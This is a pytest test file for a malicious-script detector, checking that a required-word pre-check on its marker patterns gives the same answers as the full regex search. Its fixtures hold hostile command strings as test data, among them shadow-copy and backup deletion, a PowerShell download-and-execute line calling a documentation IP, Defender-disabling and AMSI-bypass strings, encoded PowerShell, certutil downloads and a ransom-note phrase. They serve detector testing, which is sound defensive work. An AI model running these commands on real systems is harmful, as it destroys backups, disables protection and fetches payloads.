"""D1 (part 5.9): the script layer skips a marker pattern's whole-text search when
the text is ASCII and holds none of the words every match of that pattern needs.
The answer must be exactly the search's: these tests compare the two on generated
texts and on whole analyses, and check that a skipped search is never run."""

import random

import pytest

from detectors import script_analysis as S
from detectors.script_analysis import ScriptAnalyzer, ScriptResult
from tests.test_scripts import DROPPER_VBS

PATTERNS = ([(label, rx) for _cat, pats in S._COMPILED for label, rx in pats]
            + list(S._OBFUSCATION))

# Pieces that make the markers match, nearly match, or change case; and the
# non-ASCII letters that IGNORECASE folds onto ASCII ones (long s, Kelvin sign,
# dotted and dotless i), which is why non-ASCII text is always searched.
WORDS = sorted({w for need in S._NEEDS.values() for w in need})
PIECES = (WORDS + [w.upper() for w in WORDS] + [w.title() for w in WORDS] + [
    " ", "  ", "\t", "\n", "\r\n", "(", ")", "'", '"', "''", "/", "\\", ",", ".", "-", "+", "&",
    "$x", "`", "a`b", "e`x`e", "65", "chr(65) & ", "Chr(72) + ", "[char]65+", "delete",
    "shadows", "/create", "/transfer", "-enc", "-ep bypass", "-w hidden", "http://198.51.100.9/a",
    "your files have been encrypted", "set ", "{default}", "-urlcache -f ", "eval(", "Execute ",
    ".split('').reverse().join(", "saveToFile", "downloadstring", "\u017f", "\u212a", "\u0130",
    "\u0131", "\u00e9", "\u017fchta\u017fk\u017f /create", "\u212aill", "A" * 40])

# One whole match for each marker that the pieces above rarely build.
POSITIVES = [
    "Invoke-WebRequest -Uri x", "iwr 'http://198.51.100.9/a'", "certutil.exe -f -urlcache -split",
    "curl -o a http://198.51.100.9/a", "WScript.Shell\").Run(", "Shell.Application\").ShellExecute",
    "powershell -nop -enc " + "QUJD" * 6, "rundll32.exe x.dll,Main", "mshta javascript:a",
    "Win32_Process\").Create(", "wmic process call create calc",
    "bcdedit /set {default} recoveryenabled no", "bcdedit /set bootstatuspolicy ignoreallfailures",
    "wbadmin delete catalog -quiet", "Set-MpPreference -DisableRealtimeMonitoring $true",
    "Add-MpPreference -ExclusionPath C:\\", "[Ref].Assembly.GetType('AmsiUtils')", "amsiInitFailed",
    "chr(65) & " * 21, "String.fromCharCode(" + "72, " * 21, "w`r`i`t`e`-`h`o`s`t",
    "'" + "QUJD" * 110 + "'"]
PIECES = PIECES + POSITIVES + [p.upper() for p in POSITIVES]


def _texts(seed, count):
    rng = random.Random(seed)
    for _ in range(count):
        yield "".join(rng.choice(PIECES) for _ in range(rng.randint(1, 30)))


def test_most_patterns_have_required_words():
    # A parser change that loses them would only cost speed; this keeps it visible.
    assert len(S._NEEDS) >= len(PATTERNS) - 2
    for need in S._NEEDS.values():
        assert need and all(w and w.isascii() and w == w.lower() for w in need)


def test_the_pre_check_gives_the_search_answer_on_generated_texts():
    matched = {label: 0 for label, _rx in PATTERNS}
    for text in _texts(59, 6000):
        lowered = S._lower_ascii(text)
        for label, rx in PATTERNS:
            expected = rx.search(text) is not None
            assert S._search(rx, text, lowered) is expected, (label, text)
            matched[label] += expected
    # Not vacuous: the generated texts make most patterns match many times.
    assert all(n >= 5 for n in matched.values()), matched


class _NeverSearched:
    def search(self, text):
        raise AssertionError("searched although no required word is in the text")


def test_a_pattern_whose_words_are_absent_is_not_searched(monkeypatch):
    stub = _NeverSearched()
    monkeypatch.setitem(S._NEEDS, stub, ("vssadmin",))
    assert S._search(stub, "Write-Output 'quarterly report'", S._lower_ascii(
        "Write-Output 'quarterly report'")) is False


def test_non_ascii_text_is_always_searched():
    # The long s folds onto "s" under IGNORECASE, so "ſchtasks" matches the
    # scheduled-task marker; the lower-case text does not hold "schtasks".
    text = "\u017fchtasks /create /tn upd /tr c:\\x.exe"
    assert S._lower_ascii(text) is None
    result = ScriptAnalyzer().analyze_bytes(text.encode(), ScriptResult(is_script=True))
    assert result.categories.get("persistence") == ["scheduled task"]


@pytest.mark.parametrize("text", [
    DROPPER_VBS.decode(),
    "vssadmin delete shadows /all /quiet\nwbadmin delete catalog -quiet",
    "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.3/a')",
    "powershell -nop -w hidden -ep bypass -enc SQBFAFgA",
    " & ".join(f"Chr({60 + i % 30})" for i in range(25)) + "\nExecute x",
    "var m = 'All your files have been encrypted'; Write-Output 'pay now'",
    "Get-ChildItem | ForEach-Object { $_.Name }\n" * 2000,
], ids=["dropper", "recovery", "iex", "encoded", "chr-chain", "ransom-note", "long-benign"])
def test_whole_analyses_are_identical_with_and_without_the_pre_check(monkeypatch, text):
    def analyse():
        return ScriptAnalyzer().analyze_bytes(text.encode(), ScriptResult(is_script=True)).as_dict()
    with_check = analyse()
    monkeypatch.setattr(S, "_NEEDS", {})
    assert analyse() == with_check


def test_generated_scripts_analyse_identically(monkeypatch):
    texts = list(_texts(5_9, 400))
    def analyse_all():
        return [ScriptAnalyzer().analyze_bytes(t.encode(), ScriptResult(is_script=True)).as_dict()
                for t in texts]
    with_check = analyse_all()
    monkeypatch.setattr(S, "_NEEDS", {})
    assert analyse_all() == with_check


@pytest.mark.parametrize("pattern,need", [
    (r"vssadmin\s+delete", ("vssadmin",)),
    (r"abc|xy", ("abc", "xy")),
    (r"abc|\d+", None),                         # one alternative needs no word
    (r"(?:ab)?cd", ("cd",)),                    # an optional group gives nothing
    (r"x(?:hello)+y", ("hello",)),              # a repeat of at least one gives its word
    (r"x(?:hello)*y", ("x",)),
    (r"[a-z]+", None),
    (r"Start-Process", ("start-process",)),     # lower case
    (r"a\bb", ("a",)),                          # a zero-width assertion ends a word
])
def test_required_words_are_derived_soundly(pattern, need):
    import re
    assert S._need(re.compile(pattern, re.I)) == need
